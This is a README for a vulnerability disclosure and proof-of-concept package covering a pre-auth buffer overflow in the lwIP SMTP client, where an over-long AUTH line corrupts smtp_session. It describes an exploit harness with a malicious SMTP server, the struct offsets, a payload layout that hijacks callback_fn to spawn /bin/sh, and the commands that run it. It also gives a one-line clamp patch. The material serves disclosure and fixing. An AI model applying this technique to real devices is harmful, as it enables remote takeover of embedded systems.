# 01 — SMTP client: AUTH-line overflow into `tx_buf`

Server-driven heap/BSS overflow in the lwIP SMTP client. Any SMTP server
the lwIP client connects to can return an EHLO multiline whose `AUTH`
capabilities line is longer than 255 bytes; `smtp_prepare_auth_or_mail()`
copies the full line into the 255-byte `struct smtp_session::tx_buf` with
no clamp against `SMTP_TX_BUF_LEN`, and writes a NUL one byte past the
returned length.

- Writeup: https://xchglabs.com/blog/lwip-smtp-auth-overflow.html
- Upstream report: [Savannah bug #68313](https://savannah.nongnu.org/bugs/?68313)
- Affected: lwIP `2.2.1` (tag `STABLE-2_2_1_RELEASE`) and current `master`
- File / function: `src/apps/smtp/smtp.c`, `smtp_prepare_auth_or_mail()`, lines 1065 and 1068
- Class: CWE-120 / CWE-787 (buffer overflow, OOB write)
- Reach: network, pre-auth, from any reachable SMTP server

## What's in this directory

| Path | What it is |
| ---- | ---------- |
| `setup.sh`                                | Fetches lwIP 2.2.1 source from Savannah into `harness/lwip-2.2.1/` |
| `harness/`                                | End-to-end RCE harness — real `smtp.c` driven over real TCP |
| `harness/Makefile`                        | Builds the unmodified lwIP source plus our POSIX shim into `victim` |
| `harness/main.c`                          | Victim driver + `pwn()` shellcode-trampoline |
| `harness/altcp_posix.c`                   | POSIX-socket implementation of the `altcp_*` API surface |
| `harness/evil_server.py`                  | Malicious SMTP server; crafts the overflow payload |
| `harness/include/`                        | Minimal `lwipopts.h` + Linux compatibility shims |
| `standalone/poc_smtp_auth_overflow.c`     | Self-contained ASan reproducer of the arithmetic — no lwIP needed |
| `patch/smtp_txbuf_clamp.diff`             | One-line clamp patch attached to Savannah #68313 |

## Set up the environment

The harness builds the real, unmodified `src/apps/smtp/smtp.c` from the
upstream 2.2.1 release. Fetch it once:

```
./setup.sh
```

This downloads `lwip-2.2.1.zip` from Savannah, verifies its SHA-256
(`7b622662dba2383d71f874f2e494b54ae948531559c17acbe75797966d646878`),
and extracts it into `harness/lwip-2.2.1/`.

Build prerequisites: a Linux host with `gcc`, `make`, `python3`,
`curl` or `wget`, and `unzip`.

## Standalone reproducer (no lwIP needed)

A minimal C program that performs the same length arithmetic the real
`smtp_prepare_auth_or_mail` does, against the same fixed-size `tx_buf`
layout. Compile with AddressSanitizer:

```
cd standalone
gcc -fsanitize=address,undefined -fno-sanitize-recover=all \
    -g -O0 -o poc_smtp_auth_overflow poc_smtp_auth_overflow.c
./poc_smtp_auth_overflow
```

Expected output: ASan reports `heap-buffer-overflow` on the `memcpy`
into `tx_buf`, with a 505-byte write into a 255-byte buffer.

## End-to-end harness (real lwIP, real TCP, real shell)

After `./setup.sh` succeeds:

```
cd harness
make
```

Two panes:

```
# pane A — malicious SMTP server
./evil_server.py 127.0.0.1 2525

# pane B — lwIP SMTP-client victim
./victim 127.0.0.1 2525
```

`pwn()` is pinned to `0x500000` by `-Wl,--section-start=.pwn=0x500000`
so the payload bytes are build-stable and never contain `\r` (`0x0d`)
or `\n` (`0x0a`) — either would terminate the AUTH line early during
`pbuf_memfind`.

A shell pops in pane B. Type `id`, `uname -srm`, etc.

For an unattended run that pipes commands:

```
./evil_server.py 127.0.0.1 2525 &
sleep 1
echo -e "id\nuname -srm\nexit\n" | ./victim 127.0.0.1 2525
```

## How the exploit lands

`struct smtp_session` (private to `smtp.c`):

```c
struct smtp_session {
  enum smtp_session_state state;   //   0
  u16_t                   timer;   //   4
  char                    tx_buf[256]; //   6  <- write base
  struct pbuf            *p;       // 264
  const char             *from;    // 272
  u16_t                   from_len;// 280
  const char             *to;      // 288
  u16_t                   to_len;  // 296
  const char             *subject; // 304
  u16_t                   subject_len; // 312
  const char             *body;    // 320
  u16_t                   body_len; u16_t body_sent; // 328, 330
  smtp_result_fn          callback_fn;  // 336  <- HIJACK TARGET
  void                   *callback_arg; // 344
  ...
};
```

The malicious EHLO response contains an AUTH-capabilities line longer
than 255 bytes. `smtp_prepare_auth_or_mail()` calls

```c
u16_t copied = pbuf_copy_partial(s->p, s->tx_buf, (u16_t)(crlf - auth), auth);
```

with an unbounded `(crlf - auth)`, copying 346 attacker-controlled bytes
into the 256-byte `tx_buf` at struct offset 6:

```
payload[0..255]     -> tx_buf      (legitimate "AUTH PLAIN LOGIN AAAA..." prefix)
payload[256..263]   -> overflow into  s->p          (NULL  -> pbuf_free is skipped)
payload[264..329]   -> overflow into  s->from..body_sent (NULL/junk)
payload[330..337]   -> overflow into  s->callback_fn   (= &pwn)
payload[338..345]   -> overflow into  s->callback_arg  (NULL)
```

When the evil server drops the connection, lwIP delivers EOF to
`smtp_tcp_recv()` with `p == NULL`, which calls
`smtp_close() -> smtp_free()`. `smtp_free()`:

```c
smtp_result_fn fn  = s->callback_fn;     // now &pwn
void          *arg = s->callback_arg;    // now NULL
if (s->p != NULL) pbuf_free(s->p);       // s->p was nulled by overflow
smtp_free_struct(s);
if (fn != NULL) fn(arg, result, srv_err, err);   // calls pwn() -> execve("/bin/sh")
```

## What's real vs what's harness scaffolding

- The vulnerable `smtp_prepare_auth_or_mail`, its `pbuf_strstr`,
  `pbuf_memfind`, `pbuf_copy_partial`, and the trailing
  `s->tx_buf[copied] = 0;` are **real lwIP code**, compiled from
  `harness/lwip-2.2.1/` without modification.
- The corrupted `struct smtp_session` is the **real struct** allocated by
  `mem_malloc()` in the real `smtp_send_mail_alloced()`.
- `altcp_posix.c` is the only replacement: it answers the `altcp_*` API
  that `smtp.c` calls. There is no netif / TCP/IP stack, just POSIX
  sockets carrying real bytes between the lwIP client and the evil
  server.
- The `struct smtp_session_layout` in `main.c` mirrors the private struct
  from `smtp.c` purely for `offsetof()` — no instance is allocated or
  read. It exists only so the harness can compute where in the payload
  to place `&pwn`.

## The fix

Clamp the copy length to `SMTP_TX_BUF_LEN` before `pbuf_copy_partial`.
Patch: [`patch/smtp_txbuf_clamp.diff`](patch/smtp_txbuf_clamp.diff).

Apply against an unmodified 2.2.1 tree:

```
cd harness/lwip-2.2.1
patch -p1 < ../../patch/smtp_txbuf_clamp.diff
```

After patching, rebuild and rerun the harness; the `victim` runs the
SMTP session to completion and the harness reports
`smtp_done_cb hit ... exploit DID NOT take over callback_fn`.
